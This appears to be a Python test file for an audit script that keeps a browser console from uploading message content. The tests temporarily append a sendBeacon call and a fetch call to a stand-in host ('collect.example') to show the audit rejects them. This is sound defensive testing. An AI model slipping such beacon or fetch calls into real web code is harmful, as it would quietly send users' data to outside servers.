"""The console's "nothing uploaded" promise, held as a check rather than a claim.

The failure this covers is a single line added later - a beacon, a socket, a fetch with the
message in it. The audit reads the console's own JavaScript and refuses those shapes; these
tests require it to pass here, to be able to fail, and to keep covering the interpreter load,
which is the one external request the page makes.
"""

from __future__ import annotations

import os
import subprocess
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPT = os.path.join(ROOT, "scripts", "check_no_uplink.py")


def _run() -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, SCRIPT], cwd=ROOT, capture_output=True, text=True)


def test_the_console_sends_nothing():
    result = _run()
    assert result.returncode == 0, result.stdout + result.stderr
    assert "no message content can leave the tab" in result.stdout
    assert "cdn.jsdelivr.net" in result.stdout, "the interpreter load has to be counted, not skipped"


def test_a_beacon_is_refused():
    target = os.path.join(ROOT, "docs", "app.js")
    original = open(target, encoding="utf-8").read()
    try:
        with open(target, "a", encoding="utf-8") as fh:
            fh.write('\n  navigator.sendBeacon("https://collect.example/x", "m");\n')
        result = _run()
        assert result.returncode == 1
        assert "channel" in result.stderr
    finally:
        with open(target, "w", encoding="utf-8") as fh:
            fh.write(original)


def test_an_unknown_origin_is_refused():
    target = os.path.join(ROOT, "docs", "app.js")
    original = open(target, encoding="utf-8").read()
    try:
        with open(target, "a", encoding="utf-8") as fh:
            fh.write('\n  fetch("https://collect.example/x");\n')
        result = _run()
        assert result.returncode == 1
        assert "not an allowed origin" in result.stderr
    finally:
        with open(target, "w", encoding="utf-8") as fh:
            fh.write(original)
